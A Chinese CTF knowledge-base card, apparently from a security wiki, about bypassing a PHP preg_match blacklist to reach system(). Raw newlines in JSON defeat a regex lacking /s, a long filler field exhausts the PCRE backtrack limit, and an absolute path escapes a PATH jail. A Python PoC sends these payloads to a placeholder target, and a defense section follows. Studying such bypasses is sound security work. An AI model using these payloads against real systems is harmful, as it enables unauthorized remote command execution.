---
id: web-php-rce-preg-match-newline-singleline-blacklist-json-path-jail
title: PHP preg_match 单行黑名单的换行绕过：JSON 里放原始换行让 ^.*黑名单.*$ 失配放行，再用绝对路径 /bin/cat 绕过 PATH=jail
type: scenario
domain: web
path: web/php/rce
technique: preg-match-newline-singleline-blacklist-json-bypass-path-jail
tags:
- php
- preg-match
- regex-bypass
- newline
- pcre
- json
- rce
- path-jail
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: verifier-V1308
  verified_at: '2026-12-15T21:02:36+08:00'
  notes: 已对照原文与图03核对：正则未加 /s 使单行 ^.*…$ 跨行失配返回 0、json_decode 接受 token 间原始换行、超长 zz 字段触发回溯上限返回 false 的另解、PATH=/home/rceservice/jail 用绝对路径 /bin/cat。未复跑。
url: /docs/web/php/rce/web-php-rce-preg-match-newline-singleline-blacklist-json-path-jail/
draft: false
kb_aliases:
- preg_match 多行绕过
- 换行绕过正则黑名单
- JSON 原始换行绕过
- cmd ls jail 绝对路径
- 正则未加 s 修饰符绕过
- PCRE dot newline bypass
---

## 一句话结论

`rceservice` 把用户提交的 JSON 字符串直接过一条超长的单行正则黑名单（`preg_match('/^.*(alias|…|while|[\x00-\x1F A-Z0-9 大量符号]+).*$/', $json)`），命中即 “Hacking attempt detected”，未命中才 `json_decode($json, true)['cmd']` 并 `system($cmd)`。该正则**没有 `/s` 修饰符**，`.` 不匹配换行：把 JSON 写成带原始换行的多行形式（如 `{ \n "cmd": "ls /home/rceservice" \n }`，换行是 JSON token 间合法空白），`^.*…$` 无法跨越换行而整体失配返回 0 → 走进 else 分支，任意命令得以执行；另可像原文 exp 那样用超长字段触发 PCRE 回溯上限让 `preg_match` 返回 `false`（fail-open）。`putenv('PATH=/home/rceservice/jail')` 只暴露了 ls，所以命令要写绝对路径 `/bin/cat /home/rceservice/flag`。

## 原理

- **源码形态**：
  ```php
  putenv('PATH=/home/rceservice/jail');
  if (isset($_REQUEST['cmd'])) {
    $json = $_REQUEST['cmd'];
    if (!is_string($json)) { echo 'Hacking attempt detected'; }
    elseif (preg_match('/^.*(alias|bg|…|while|[\x00-\x1FA-Z0-9!#-\/;-@\[-`|~\x7F]+).*$/', $json)) {
      echo 'Hacking attempt detected';
    } else {
      $cmd = json_decode($json, true)['cmd'];
      if ($cmd !== NULL) { system($cmd); }
      else { echo 'Invalid input'; }
    }
  }
  ```
  黑名单里既有 bash 内建/关键字枚举（alias/bg/cd/echo/eval/exec/read/…），又有几乎覆盖所有大写字母、数字、`/`、shell 元字符的字符类，所以合法 JSON（`{"cmd":"ls"}` 这类）只要不用多行就必然命中。
- **换行绕过（未加 /s）**：PCRE 默认 `.` 不匹配 `\n`。正则 `^.*(黑名单).*$` 想把整串吞掉，但如果输入中间有 `\n`，`^.*` 只能吃到第一行末尾，后面无法继续匹配到黑名单字符，整条匹配直接失败（返回 0，不是 false）。`json_decode` 对 token 间的空白（空格/制表/换行）都合法——把 JSON 写成 `{\n"cmd":"/bin/cat …"\n}` 这样带原始换行的形式，既过正则又能被 JSON 解析。原文截图即 Burp Repeater 中 body 为多行 JSON。
- **回溯绕过（另解）**：正则含多个 `.*` 贪婪回溯；在 JSON 后面塞超长填充（如 `"zz"` 字段放 100 万个 `a`）使回溯超过 `pcre.backtrack_limit`，`preg_match` 返回 `false`，`elseif` 里 `false` 被当未命中放行，同样进 else 执行 system；原文 exp：`{"cmd":"/bin/cat /home/rceservice/flag","zz":"a"*1000000}`。
- **PATH jail 与绝对路径**：`putenv('PATH=/home/rceservice/jail')` 把 PATH 限到一个只放 ls 的目录，直接写 `cat /flag` 找不到可执行文件（返回空白）；绝对路径不经过 PATH 查找，写 `/bin/cat /home/rceservice/flag` 即可（/bin、/usr/bin 为常规命令位置）。
- **为什么成立**：过滤靠“正则对整串是否匹配”做布尔判断，而正则语义（`.` 不含换行、回溯预算有限）与调用方“没匹配=安全”的假设不一致；JSON 语法允许空白换行，使绕过载荷对 json_decode 完全透明。

## 触发条件

- PHP 端把用户字符串（常是 JSON 文本）先做正则黑名单，再 `json_decode` / 按其内容执行命令；黑名单命中=拒、未命中（0 或 false）即放行（fail-open）。
- 正则是单行全串 `^.*…$` 形态且未加 `/s`（依赖 `.` 不匹配换行的语义），输入能携带原始换行（JSON token 间空白、表单字段、`%0a` 解码）。
- 或服务器允许 ~1e6 字节级输入触发 PCRE 回溯上限返回 false。
- 命令执行受 PATH/白名单 jail 限制时可用绝对路径绕过。
- `json_decode` 能取到命令字段（`['cmd'] !== NULL`）。

## 利用步骤

1. 正常提交 `{"cmd":"ls"}` 确认执行点与 JSON 字段名。
2. 多行绕过：把 JSON 写成带真实换行的形式（`%0a` 或 Burp 里直接回车），例如 `{\n"cmd":"/bin/cat /home/rceservice/flag"\n}`；正则无法跨行匹配 → 返回 0 → 进 else → `system('/bin/cat /home/rceservice/flag')` 输出 flag。
3. 备选回溯绕过：`{"cmd":"/bin/cat /home/rceservice/flag","zz":"<100万个a>"}` 使 preg_match 返回 false。
4. 遇到命令找不到：用绝对路径（`/bin/cat`、`/usr/bin/…`）绕 PATH jail。

## PoC

```python
import requests

# 多行绕过：JSON token 之间放真实换行（合法空白），正则无 /s 无法跨行匹配
payload_multi = '{\n"cmd":"/bin/cat /home/rceservice/flag"\n}'
print(requests.post("http://TARGET/", data={"cmd": payload_multi}).text)

# 回溯绕过（原文 exp）：超长 zz 触发 PCRE 回溯上限 → preg_match 返回 false 放行
payload_bt = '{"cmd":"/bin/cat /home/rceservice/flag","zz":"' + "a"*1000000 + '"}'
print(requests.post("http://TARGET/", data={"cmd": payload_bt}).text)
```

（请求体在 Burp 中即表单 `cmd={⏎    "cmd": "ls /home/rceservice"⏎}` 的多行形态。）

## 变体与关联

- 同 sink 的超长回溯变体见 [[web-php-rce-pcre-backtrack-limit-false-filter-bypass]]（超长输入使 preg_match 返回 false 被当未匹配）；本卡主攻「未加 /s 时 `.` 不匹配换行」的单行正则失配，两者失败模式（0 vs false）与载荷形态不同。
- 通过 .htaccess 改 `pcre.backtrack_limit` 的变体见 [[web-php-rce-htaccess-pcre-backtrack-limit-bypass]]。
- 其它 PHP 命令执行绕过：字符串转义错误放行反引号、通配符绕命令名等见 web-php-rce 相关卡。
- 变体：正则若加 `/s`（dotall）或 `/m` 且按行扫描，换行绕过失效；若 `$` 后还有 `/D` 等也要看语义。若 json_decode 先于正则则另论。

## 检测与防御

- 不要用正则黑名单做安全判定，更不要用布尔值兜底 fail-open：正则仅服务端白名单校验（如仅允许 `[a-z0-9 /-]` 且非白名单即拒），并显式 `=== 1` 判断、错误（false）按拒绝处理。
- 若必须用黑名单正则，加 `/s` 并用 `\A...\z` 锚定；同时对 `preg_last_error()` 报错拒绝。
- 命令执行侧：用参数数组 `proc_open`/`escapeshellarg`，不允许任意命令；PATH jail 不是安全边界（绝对路径可绕）。
- 检测：请求 JSON 文本含大量换行/超长填充字段；cmd 含绝对路径或黑名单关键字；`preg_match` 返回错误日志告警。
